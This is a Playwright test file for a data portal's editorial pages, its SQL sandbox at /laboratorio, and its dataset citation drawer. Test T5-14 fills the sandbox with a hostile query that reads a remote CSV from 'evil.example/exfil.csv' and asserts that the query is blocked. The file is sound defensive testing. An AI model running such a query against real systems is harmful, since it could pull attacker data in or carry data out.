import { expect, test } from '@playwright/test';
import {
  assertForce11ShaFixity,
  assertInstitutionalPortalShell,
  assertZeroHorizontalOverflow,
  clickTopNavEntry,
  openCitationWidget,
  triggerBeforeMatchAndAssertRevealed,
} from '../../helpers/catalog-fixtures';
import { assertZeroLayer1Jargon } from '../../helpers/jargon-guard';
import { CANONICAL_ORIGIN_PREFIX } from '../../helpers/jsonld-validator';
import { extractAppPathname, gotoApp } from '../../helpers/routes';
import { WasmAndNetworkGuard } from '../../helpers/wasm-guard';

function hasBalancedBraces(bibtex: string): boolean {
  let depth = 0;
  for (const ch of bibtex) {
    if (ch === '{') depth += 1;
    else if (ch === '}') {
      depth -= 1;
      if (depth < 0) return false;
    }
  }
  return depth === 0;
}

test.describe('Tier 5 — White-Box Seam 5: Strict 0-KB WASM/Analytical Chunk Boundary, /laboratorio Sandbox & Teardown, FORCE11 Citations & /tableros Hygiene (T5-13..T5-15)', () => {
  test('T5-13: Continuous multi-surface editorial traversal loads 0 bytes of WASM and 0 lazy analytical chunks (duckdb/vega/leaflet) while loading >= 3 self-hosted .woff2 fonts', async ({
    page,
    baseURL,
  }) => {
    const guard = WasmAndNetworkGuard.attach(page);

    const editorialRoutes = [
      '/',
      '/graficas',
      '/paquetes/bcb-semanal/views/evolucion_rin',
      '/tableros',
      '/catalogo?tab=cruces',
      '/paquetes/ine-dpa',
      '/paquetes/agetic-data/concepts/digital_citizenship',
      '/paquetes/ine-dpa/departamentos/02',
      '/acerca',
      '/documentacion',
    ];

    for (const route of editorialRoutes) {
      await gotoApp(page, route, { baseURL });
      await assertInstitutionalPortalShell(page, `T5-13:${route}`);
      await expect(page.locator('h1')).toHaveCount(1);
    }

    const snap = guard.snapshot();
    expect(snap.wasmHits).toEqual([]);
    expect(
      snap.analyticalChunkHits,
      'Expected 0 lazy-duckdb, lazy-vega, or lazy-leaflet JS chunks outside /laboratorio'
    ).toEqual([]);
    expect(snap.externalFontHits).toEqual([]);
    expect(snap.externalCdnHits).toEqual([]);
    expect(snap.localWoff2Loaded.length).toBeGreaterThanOrEqual(3);
    guard.assertCleanEditorialSurface('T5-13');
  });

  test('T5-14: Opt-in /laboratorio contextual query handoff (?view=...&dataset=...), sandbox SQL guard, and rapid unmount teardown back to /graficas emit 0 uncaught errors', async ({
    page,
    baseURL,
  }) => {
    const guard = WasmAndNetworkGuard.attach(page, {
      allowExternalMapTiles: true,
    });

    await gotoApp(
      page,
      '/laboratorio?view=bcb-semanal%3Aviews%2Fevolucion_rin&dataset=bcb-semanal%3Adataset',
      { baseURL }
    );
    await assertInstitutionalPortalShell(page, 'T5-14:laboratorio');
    await guard.assertLaboratorioWorkbenchLoaded('T5-14:workbench');

    const sqlEditor = page.locator('main textarea[aria-label="Consulta SQL"]').first();
    await expect(sqlEditor).toBeVisible();
    await expect(sqlEditor).toHaveValue(/FROM bcb_reservas/i);
    await expect(page.locator('main .editorial-chart-frame p').first()).not.toHaveText(
      'bcb-semanal:dataset'
    );

    const runBtn = page
      .locator('main button')
      .filter({ hasText: /Ejecutar consulta/i })
      .first();
    await expect(runBtn).toBeVisible();
    await expect(runBtn).toBeEnabled();

    await sqlEditor.fill("SELECT * FROM read_csv_auto('https://evil.example/exfil.csv')");
    await runBtn.click();
    await expect(page.locator('main')).toContainText(
      /SECURITY_BLOCKED|no permitid|bloquead|seguridad/i
    );

    await clickTopNavEntry(page, 'Gráficas');
    await expect.poll(() => extractAppPathname(page.url(), baseURL)).toBe('/graficas');
    await expect(page.locator('h1')).toHaveText(/^Gráficas$/);

    const postTeardownSnap = guard.snapshot();
    expect(postTeardownSnap.pageErrors).toEqual([]);
    expect(postTeardownSnap.failedSubresources).toEqual([]);
  });

  test('T5-15: FORCE11 CitationDrawer (beforematch tabpanel reveal, balanced BibTeX, parseable CSL-JSON, Python datos_bo) & /tableros (0 iframes, 0 datos-bo-stats, 0 /paquetes/null, www. URLs)', async ({
    page,
    baseURL,
  }) => {
    const guard = WasmAndNetworkGuard.attach(page);

    await gotoApp(page, '/paquetes/bcb-semanal/dataset', { baseURL });
    const drawer = await openCitationWidget(page);

    const bibtexTab = drawer.getByRole('tab', { name: /^BibTeX$/i }).first();
    const bibtexTabId = await bibtexTab.getAttribute('id');
    expect(bibtexTabId).toBeTruthy();

    const hiddenBibPanel = drawer.locator(
      `[role="tabpanel"][aria-labelledby="${bibtexTabId}"][hidden="until-found"]`
    );
    await triggerBeforeMatchAndAssertRevealed(page, hiddenBibPanel, 'T5-15:bibtex-bm');
    await expect(bibtexTab).toHaveAttribute('aria-selected', 'true');

    const bibtexCode = await drawer
      .locator('[role="tabpanel"]:not([hidden]) code')
      .innerText();
    expect(bibtexCode).toMatch(/^@(?:dataset|misc)\{/);
    expect(hasBalancedBraces(bibtexCode)).toBe(true);
    expect(bibtexCode).toContain(`${CANONICAL_ORIGIN_PREFIX}/paquetes/bcb-semanal/dataset`);
    assertForce11ShaFixity(bibtexCode, 'T5-15:bibtex-fixity');

    await drawer.getByRole('tab', { name: /^CSL-JSON$/i }).click();
    const cslRaw = await drawer
      .locator('[role="tabpanel"]:not([hidden]) code')
      .innerText();
    const cslObj = JSON.parse(cslRaw) as Record<string, unknown>;
    expect(cslObj.URL).toBe(`${CANONICAL_ORIGIN_PREFIX}/paquetes/bcb-semanal/dataset`);
    expect(String(cslObj.DOI || '')).toMatch(/^10\.\d{4,9}\//);

    await drawer.getByRole('tab', { name: /Python/i }).click();
    const pyCode = await drawer
      .locator('[role="tabpanel"]:not([hidden]) code')
      .innerText();
    expect(pyCode).toContain('import datos_bo as db');

    await gotoApp(page, '/tableros', { baseURL });
    await assertInstitutionalPortalShell(page, 'T5-15:tableros');

    const tablerosAudit = await page.evaluate(() => {
      const cards = document.querySelectorAll('main article');
      const iframes = document.querySelectorAll('iframe');
      const hrefs = Array.from(document.querySelectorAll('main a[href]')).map(
        (a) => a.getAttribute('href') || ''
      );
      return {
        cardCount: cards.length,
        iframeCount: iframes.length,
        hasDatosBoStats: (document.querySelector('main')?.textContent || '').includes(
          'datos-bo-stats'
        ),
        badNullBundleHrefs: hrefs.filter((h) =>
          /\/paquetes\/(?:null|undefined)(?:\/|$)/i.test(h)
        ),
        bareNonWwwHrefs: hrefs.filter((h) =>
          /^https?:\/\/andreschirinos\.com(?=\/|$)/i.test(h)
        ),
      };
    });

    expect(tablerosAudit.cardCount).toBeGreaterThanOrEqual(18);
    expect(tablerosAudit.iframeCount).toBe(0);
    expect(tablerosAudit.hasDatosBoStats).toBe(false);
    expect(tablerosAudit.badNullBundleHrefs).toEqual([]);
    expect(tablerosAudit.bareNonWwwHrefs).toEqual([]);

    await assertZeroLayer1Jargon(page, 'T5-15:tableros-jargon');
    await assertZeroHorizontalOverflow(page, 'T5-15:tableros-overflow');
    guard.assertCleanEditorialSurface('T5-15');
  });
});
